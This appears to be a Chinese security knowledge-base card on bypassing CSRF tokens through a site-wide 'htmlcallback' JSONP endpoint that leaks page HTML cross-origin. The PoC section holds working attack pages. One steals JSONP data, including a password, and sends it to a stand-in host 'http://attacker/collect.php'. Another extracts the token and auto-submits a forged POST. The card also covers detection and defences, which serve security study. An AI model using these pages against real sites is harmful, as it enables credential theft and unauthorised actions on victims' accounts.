---
id: web-generic-csrf-jsonp-htmlcallback-page-source-token-extract-bypass
title: 全站 htmlcallback JSONP 返回操作页 HTML 源码：正则提取隐藏 CSRF token 后自动提交表单绕过 Token 防护
type: scenario
domain: web
path: web/generic/csrf
technique: jsonp-htmlcallback-page-source-csrf-token-extract
tags:
- jsonp
- hijacking
- cross-origin
- csrf
- token
- html-source
- callback
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T15:20:16+08:00'
  notes: 已对照原文核对 content.md 与 3 张截图：htmlcallback/jscallback 整页 HTML JSONP 返回 obj['html']，正则提取 token 后隐藏表单提交 CSRF，原理/触发条件/PoC 与原文一致（03.png 为 'hehehe({'html':'<!DOCTYPE' 回显，原文注明截图未改 callback 值）。原文未给出 htmlcallback 端点完整返回与受影响组件版本，未设 affected_versions；dedup 对比 web-generic-jsonp-hijack-script-credential-read-token-theft 差异成立（整页 HTML 源码提取 vs JSON 字段直取）。未验证点：未在真实目标复测。
url: /docs/web/generic/csrf/web-generic-csrf-jsonp-htmlcallback-page-source-token-extract-bypass/
draft: false
kb_aliases:
- JSONP 绕过 CSRF token
- htmlcallback JSONP
- jscallback HTML 页面源码 JSONP
- JSONP 读取页面源码获取 CSRF token
- 整页 HTML JSONP 劫持
- HTML 型 JSONP token 窃取
---

## 一句话结论

当站点存在“整页 HTML 源码型 JSONP”接口（在任意页面 URL 后加 `htmlcallback`/`jscallback` 之类的回调参数，服务端就把该页 HTML 包进 `回调({html:'<页面源码>'})` 返回），攻击者可在自己的页面用 `<script src>` 跨域拿到受害者已登录会话下操作页的完整源码，用正则从源码中取出隐藏的 CSRF token，再动态创建带该 token 的隐藏表单并 `submit()`，从而绕过 token 防护完成 CSRF。

## 原理

- **JSONP 回调劫持的本质**：`<script src>` 不受同源策略限制，目标返回的 `回调({...})` 会在调用方（攻击者）页面上下文执行，回调函数由攻击者定义，因此响应里的数据（无论是 JSON 字段还是整页 HTML 字符串）都归攻击者所有。
- **HTML 型 JSONP 是“页面源码的外泄口”**：普通 JSONP 只泄露某个接口的数据；这里的回调参数（原文在站点请求里观察到 `jscallback` 和 `htmlcallback`，疑似出现在全站通用代码/公共 JS 中）对**任意页面**都生效——在操作页 URL 后追加 `htmlcallback=test`，返回的是 `test({html:'<!DOCTYPE html>...'})` 形式的整页源码。攻击者因此不需要专门的“返回 token 的 JSON 接口”，只要能访问到渲染出表单的页面，就能读到页面里的隐藏 token。
- **为什么能绕过 token 防护**：CSRF token 的保密性原本依赖同源策略——跨站页面读不到目标站页面源码，也就拿不到 token。JSONP 主动放弃同源保护，把页面源码交给任意调用方，token 就暴露了；而服务端校验 token 时看到的是受害者会话的合法 token，校验通过，因为“请求是否来自本站渲染过的表单”这一前提被破坏。
- **凭证随请求携带**：script 请求由受害者浏览器发起，会带上目标域的会话 Cookie（前提是 Cookie 随跨站子资源发送，如 `SameSite=None` 或旧浏览器）。响应中的页面源码是受害者登录态下渲染的，token 与受害者会话绑定。
- **整页式与数据式 JSONP 的区别**：数据式 JSONP 的 token 直接在响应 JSON 里（如 `{token:'...'}`）；HTML 式 JSONP 的 token 嵌在返回的页面源码中（隐藏 input、`var token = "..."` 之类），需要先拿到源码再正则提取。两者都靠劫持 callback 得到，但泄露面/发现方式不同：后者常因全站公共代码对每个页面统一包装回调而发散到所有功能页。

## 触发条件

- 站点存在整页源码型 JSONP 泄漏：`htmlcallback`、`jscallback` 等回调参数在目标操作页（或全站任意页面）上生效，返回 JS 函数包裹的页面 HTML，且该请求依赖登录态、不校验 Referer/Origin；
- 常见成因：全站通用模板或公共 JS 对每个 URL 都开启回调包装；
- 目标操作的关键表单使用隐藏字段/页面变量形式的 CSRF token，且服务端仅校验 token（无 Referer 校验，或 Referer 校验可绕过）；
- 受害者已在目标站登录，且会话 Cookie 能随跨站 `<script>` 子资源请求发送；
- 攻击者能把恶意页面投递给受害者（钓鱼链接、留言、水坑等）并有可回传数据的位置。

## 利用步骤

1. 观察目标站请求，发现存在 `jscallback`、`htmlcallback` 之类的回调参数；在已知返回敏感信息的 URL 后追加这两个参数，确认返回 JS 回调包装（若返回 `hello({...})` 且随 `callback` 值变化即存在 JSONP）。
2. 扩大验证：对全站多个页面（尤其含表单的操作页）尝试 `?htmlcallback=test`，返回 `test({html:'<!DOCTYPE ...'})` 说明全站整页源码可跨域读取（全站通用代码缺陷）。
3. 查看目标操作页源码，确认表单有隐藏 token（如页面源码中 `token = "..."` 形式），并确认该操作接口的表单字段名、提交地址与方法。
4. 写攻击页：定义回调函数 `test(obj)`，取 `obj['html']` 得到整页源码，用正则 `content.match('token = "(.*?)"')[1]` 提取 token；动态创建 `<form method="POST" action="操作接口">`，追加 `hidden` 输入 `token=token`，`appendChild` 后 `form.submit()`。
5. 页面里再放 `<script src="http://victim/caozuo.html?htmlcallback=test">`；受害者访问攻击页即带其会话拉取操作页 HTML、提取 token 并自动提交，完成 CSRF。
6. 若另一功能点还校验 Referer，需先绕过 Referer（空 Referer、过滤不严谨等），再复用同一流程。

## PoC

本地最小 JSONP 复现（服务端回显 callback 的 PHP）：

```php
<?php
header('Content-type: application/json');
$callback = $_GET["callback"];
$json_data = '{"customername1":"user1","password":"12345678"}';
echo $callback . "(" . $json_data . ")";
?>
```

请求 `JSONP_callback.php?callback=hello` 返回 `hello({"customername1":"user1","password":"12345678"})`。

攻击页（JSONP 劫持 + 自动外带）：

```html
<html><head><title>test</title><meta charset="utf-8">
<script type="text/javascript">
function hehehe(obj){
    alert(obj["password"]);                     // 受害者看到的弹窗，可删去做到无感
    var myForm = document.createElement("form");
    myForm.action = "http://attacker/collect.php";
    myForm.method = "GET";
    for (var k in obj) {
        var myInput = document.createElement("input");
        myInput.setAttribute("name", k);
        myInput.setAttribute("value", obj[k]);
        myForm.appendChild(myInput);
    }
    document.body.appendChild(myForm);
    myForm.submit();
    document.body.removeChild(myForm);
}
</script></head>
<body>
<script type="text/javascript" src="http://victim/JSONP_callback.php?callback=hehehe"></script>
</body></html>
```

绕过 CSRF token 的攻击页（核心场景）：

```html
<html><head><title>test</title><meta charset="utf-8"></head>
<body>
<div id="test"></div>
<script type="text/javascript">
function test(obj){
    var content = obj['html'];                         // 跨域读到的操作页整页 HTML
    var token = content.match('token = "(.*?)"')[1];   // 从页面源码提取隐藏 token
    var parent = document.getElementById("test");
    var child = document.createElement("form");
    child.method = "POST";
    child.action = "http://victim/del.html";
    child.id = "test1";
    parent.appendChild(child);
    var form = document.getElementById("test1");
    var child_1 = document.createElement("input");
    child_1.type = "hidden"; child_1.name = "token"; child_1.value = token;
    form.appendChild(child_1);
    form.submit();
}
</script>
<script type="text/javascript" src="http://victim/caozuo.html?htmlcallback=test"></script>
</body></html>
```

注：PoC 中操作接口/参数名按原文示意改写，原文仅给出 `del.html`、`caozuo.html`；原文未给出 htmlcallback 端点的实际返回全文。

## 变体与关联

- **数据式 JSONP 直接泄露 token**：若 JSONP 端点本身返回 `{username, password, token}`，则无需整页源码，直接从 JSON 字段取 token 后提交表单——属同一手法的经典形态，见 [[web-generic-jsonp-hijack-script-credential-read-token-theft]]。本卡的差异点在于 token 不在 JSON 字段中，而是借全站 `htmlcallback` 拿到整页 HTML 后再正则提取。
- **JSONP 遇 Referer 校验**：见 [[web-generic-jsonp-referer-check-meta-no-referrer-bypass]]。
- **callback 注入 XSS**：把 callback 值写成标签（`?callback=<script>alert()</script>`）在响应为 `text/html` 时会形成反射型 XSS，见 [[web-generic-xss-jsonp-callback-html-content-type-reflected-xss]]；这是同源 XSS 路径下读 token 的对照，见 [[web-generic-csrf-xss-same-origin-token-iframe-bypass]]。
- **JSONP 敏感端点挖掘**：登录态下用 DevTools/代理关键词过滤与重放验证批量发现 callback 端点，见 [[pentest-recon-jsonp-sensitive-endpoint-automated-discovery]]。
- **相关 CSRF token 绕过手法**：token 未绑定会话 [[web-generic-csrf-token-not-bound-to-session-cross-account-reuse]]、仅 POST 校验切 GET [[web-generic-csrf-token-validation-request-method-get-bypass]]、Referer 弱校验 [[web-generic-csrf-referer-weak-validation-subdomain-query-unsafe-url]]。

## 检测与防御

- **不在会输出整页 HTML/会话数据的地方开放 JSONP**：移除全站性的 `htmlcallback`/`jscallback` 回调包装；JSONP 只允许用于公开非敏感数据，且限定具体端点；敏感页面不返回任何形式的 callback 包装。
- **严控 callback 参数**：白名单函数名（仅 `[A-Za-z0-9_$]+` 等标识符）、限制长度，禁止任意函数名与标签字符。
- **响应头收紧**：统一 `Content-Type: application/json; charset=utf-8` 并加 `X-Content-Type-Options: nosniff`；JSON 输出前加 `/**/` 或 `while(1);` 等防脚本执行的前缀（不影响 JSON 解析，可降低被当脚本引用读取的风险）。
- **敏感操作防护组合**：CSRF token 绑定会话且一次性/短期有效，Cookie 设 `SameSite=Lax/Strict`，服务端校验 Referer/Origin，不只依赖 token 单点。
- **检测**：对任意页面 URL 追加 `htmlcallback=x`、`jscallback=x`、`callback=x`，看是否返回 JS 包装的页面源码（含 `{html:` 或 `<!DOCTYPE` 字样）；审计模板/公共 JS 是否对所有页面统一注入回调参数。
